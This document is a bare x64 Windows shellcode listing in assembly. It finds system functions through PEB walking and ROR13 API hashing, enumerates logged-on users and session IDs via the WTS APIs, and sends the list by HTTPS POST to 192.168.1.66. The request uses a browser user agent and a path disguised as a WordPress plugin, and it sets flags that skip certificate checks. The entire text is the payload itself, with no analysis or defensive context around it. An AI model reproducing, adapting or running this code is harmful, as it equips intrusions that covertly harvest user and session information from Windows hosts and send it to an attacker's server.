start:
    cld
    push rbp
    push rbx
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 4096
    and rsp, 0xFFFFFFFFFFFFFFF0

peb_walk:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

find_k32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]
    cmp byte ptr [rsi + 24], 0
    jne find_k32
    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne find_k32
    mov r12, rbx

get_k32_apis:
    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0x0ffd97fb
    call lookup_api
    mov [rbp - 16], rax

    mov rcx, r12
    mov r8d, 0xc1634af9
    call lookup_api
    mov [rbp - 160], rax

load_wininet:
    mov rax, 0x2e74656e696e6977
    mov [rbp - 512], rax
    mov eax, 0x006c6c64
    mov [rbp - 504], eax
    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32
    mov r13, rax

get_wininet_apis:
    mov rcx, r13
    mov r8d, 0x57e84429
    call lookup_api
    mov [rbp - 24], rax

    mov rcx, r13
    mov r8d, 0x1e4be80e
    call lookup_api
    mov [rbp - 32], rax

    mov rcx, r13
    mov r8d, 0xf7de769f
    call lookup_api
    mov [rbp - 40], rax

    mov rcx, r13
    mov r8d, 0x2de6be9d
    call lookup_api
    mov [rbp - 48], rax

    mov rcx, r13
    mov r8d, 0xfa9b69c7
    call lookup_api
    mov [rbp - 56], rax

    mov rcx, r13
    mov r8d, 0xf5efa00d
    call lookup_api
    mov [rbp - 64], rax

load_wtsapi32:
    mov rax, 0x3233697061737477
    mov [rbp - 512], rax
    mov dword ptr [rbp - 504], 0x6c6c642e
    mov byte ptr [rbp - 500], 0
    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32
    test rax, rax
    jz ti_done
    mov r10, rax

get_wtsapi32_apis:
    mov rcx, r10
    mov r8d, 0x0ee04615
    call lookup_api
    mov [rbp - 88], rax

    mov rcx, r10
    mov r8d, 0xbddecf98
    call lookup_api
    mov [rbp - 96], rax

    mov rcx, r10
    mov r8d, 0x91d4ae85
    call lookup_api
    mov [rbp - 104], rax

load_advapi32:
    mov rax, 0x3233697061766461
    mov [rbp - 512], rax
    mov dword ptr [rbp - 504], 0x6c6c642e
    mov byte ptr [rbp - 500], 0
    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32
    mov r11, rax

get_advapi32_apis:
    mov rcx, r11
    mov r8d, 0x591ea70f
    call lookup_api
    mov [rbp - 72], rax

    mov rcx, r11
    mov r8d, 0xdbdb6e5a
    call lookup_api
    mov [rbp - 80], rax

inet_open:
    mov rax, 0x2f616c6c697a6f4d
    mov [rbp - 512], rax
    mov eax, 0x00302e35
    mov [rbp - 504], eax
    lea rcx, [rbp - 512]
    xor r9, r9
    xor r8, r8
    xor rdx, rdx
    sub rsp, 48
    mov qword ptr [rsp + 32], r9
    call [rbp - 24]
    add rsp, 48
    test rax, rax
    jz ti_done
    mov r14, rax

inet_connect:
    mov rax, 0x2e3836312e323931
    mov [rbp - 512], rax
    mov eax, 0x36362e31
    mov [rbp - 504], eax
    mov byte ptr [rbp - 500], 0
    lea rdx, [rbp - 512]
    mov rcx, r14
    mov r8, 443
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov rax, 3
    mov qword ptr [rsp + 40], rax
    xor rax, rax
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], rax
    call [rbp - 32]
    add rsp, 64
    test rax, rax
    jz close_inet_session
    mov r15, rax

execute_payload:
    xor rcx, rcx
    xor edx, edx
    mov r8d, 1
    lea r9, [rbp - 128]
    sub rsp, 48
    lea rax, [rbp - 136]
    mov qword ptr [rsp + 32], rax
    call [rbp - 88]
    add rsp, 48
    test eax, eax
    jz wts_fail_enum

    lea rdi, [rbp - 4096]
    mov r12, qword ptr [rbp - 128]
    mov r13d, dword ptr [rbp - 136]
    test r13d, r13d
    jz wts_empty_sessions

wts_sess_loop:
    test r13d, r13d
    jz wts_free_array
    mov edx, dword ptr [r12]

    xor rcx, rcx
    mov r8d, 5
    lea r9, [rbp - 144]
    sub rsp, 48
    lea rax, [rbp - 152]
    mov qword ptr [rsp + 32], rax
    call [rbp - 96]
    add rsp, 48
    test eax, eax
    jz wts_next_iter

    mov rsi, qword ptr [rbp - 144]
    test rsi, rsi
    jz wts_free_q

wts_copy_u:
    lea rax, [rbp - 1024]
    cmp rdi, rax
    jae wts_free_q

    mov rax, rdi
    sub rax, rbp
    neg rax
    sub eax, 1024
    jle wts_free_q

    mov ecx, 65001
    xor edx, edx
    mov r8, rsi
    mov r9d, -1
    sub rsp, 64
    mov qword ptr [rsp + 32], rdi
    mov qword ptr [rsp + 40], rax
    xor eax, eax
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], rax
    call [rbp - 160]
    add rsp, 64
    test eax, eax
    jz wts_free_q
    dec eax
    jz wts_free_q
    add rdi, rax

wts_after_user:
    mov rax, 0x6973736573207c20
    mov [rbp - 240], rax
    mov dword ptr [rbp - 232], 0x003d6e6f
    lea rsi, [rbp - 240]

wts_copy_session_tag:
    mov dl, [rsi]
    test dl, dl
    jz wts_format_session_id
    lea rax, [rbp - 1024]
    cmp rdi, rax
    jae wts_free_q
    mov [rdi], dl
    inc rsi
    inc rdi
    jmp wts_copy_session_tag

wts_format_session_id:
    mov eax, dword ptr [r12]
    lea rsi, [rbp - 192]
    mov rcx, rsi
    mov ebx, 10
    test eax, eax
    jnz wts_sid_loop
    mov byte ptr [rsi], '0'
    inc rsi
    jmp wts_sid_done

wts_sid_loop:
    xor edx, edx
    div ebx
    add dl, '0'
    mov [rsi], dl
    inc rsi
    test eax, eax
    jnz wts_sid_loop

wts_sid_done:
    mov byte ptr [rsi], 0
    dec rsi

wts_sid_reverse:
    cmp rcx, rsi
    jge wts_sid_emit
    mov al, [rcx]
    mov dl, [rsi]
    mov [rcx], dl
    mov [rsi], al
    inc rcx
    dec rsi
    jmp wts_sid_reverse

wts_sid_emit:
    lea rsi, [rbp - 192]

wts_copy_session_id:
    mov dl, [rsi]
    test dl, dl
    jz wts_copy_done
    lea rax, [rbp - 1024]
    cmp rdi, rax
    jae wts_free_q
    mov [rdi], dl
    inc rsi
    inc rdi
    jmp wts_copy_session_id

wts_copy_done:
    lea rax, [rbp - 1025]
    cmp rdi, rax
    jae wts_free_q
    mov byte ptr [rdi], 13
    inc rdi
    mov byte ptr [rdi], 10
    inc rdi

wts_free_q:
    mov rcx, qword ptr [rbp - 144]
    test rcx, rcx
    jz wts_next_iter
    sub rsp, 32
    call [rbp - 104]
    add rsp, 32

wts_next_iter:
    add r12, 24
    dec r13d
    jmp wts_sess_loop

wts_empty_sessions:
    mov rax, 0x6973736573206f4e
    mov qword ptr [rbp - 4096], rax
    mov rax, 0x00000a0d2e736e6f
    mov qword ptr [rbp - 4088], rax
    lea rdi, [rbp - 4096]
    add rdi, 14
    jmp wts_free_array

wts_free_array:
    mov rcx, qword ptr [rbp - 128]
    test rcx, rcx
    jz wts_set_len
    sub rsp, 32
    call [rbp - 104]
    add rsp, 32
    jmp wts_set_len

wts_fail_enum:
    mov rax, 0x696166206d756e65
    mov qword ptr [rbp - 4096], rax
    mov rax, 0x0000000a0d64656c
    mov qword ptr [rbp - 4088], rax
    lea rdi, [rbp - 4096]
    add rdi, 13

wts_set_len:
    lea rax, [rbp - 4096]
    sub rdi, rax
    mov qword ptr [rbp - 104], rdi
    jmp post_result

post_result:
    mov eax, 0x54534f50
    mov dword ptr [rbp - 512], eax
    mov byte ptr [rbp - 508], 0
    lea rdx, [rbp - 512]

    mov rax, 0x772f65726168732f
    mov [rbp - 560], rax
    mov rax, 0x6e65746e6f632d70
    mov [rbp - 552], rax
    mov rax, 0x6e6967756c702f74
    mov [rbp - 544], rax
    mov rax, 0x646567676f6c2f73
    mov [rbp - 536], rax
    mov rax, 0x006e6f2d
    mov [rbp - 528], rax
    lea r8, [rbp - 560]

    mov rcx, r15
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov qword ptr [rsp + 40], r9
    mov eax, 0x84803000
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], r9
    call [rbp - 40]
    add rsp, 64
    test rax, rax
    jz close_inet_session
    mov [rbp - 112], rax

ssl_option:
    mov dword ptr [rbp - 120], 0x3380
    mov rcx, [rbp - 112]
    mov edx, 31
    lea r8, [rbp - 120]
    mov r9, 4
    sub rsp, 32
    call [rbp - 64]
    add rsp, 32

http_post:
    mov rcx, [rbp - 112]
    xor rdx, rdx
    xor r8, r8
    mov rax, [rbp - 104]
    lea r9, [rbp - 4096]
    sub rsp, 48
    mov qword ptr [rsp + 32], rax
    call [rbp - 48]
    add rsp, 48

close_http_request:
    mov rcx, [rbp - 112]
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

close_inet_connect:
    mov rcx, r15
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

close_inet_session:
    mov rcx, r14
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32

ti_done:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rdi
    pop rsi
    pop rbx
    pop rbp
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

ti_name_scan:
    jecxz ti_api_miss
    dec ecx
    mov esi, [r12 + rcx * 4]
    add rsi, rbx
    xor eax, eax
    xor edx, edx

ti_ror13_loop:
    lodsb
    test al, al
    jz ti_hash_cmp
    ror edx, 13
    add edx, eax
    jmp ti_ror13_loop

ti_hash_cmp:
    cmp edx, r8d
    jne ti_name_scan

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

ti_api_miss:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
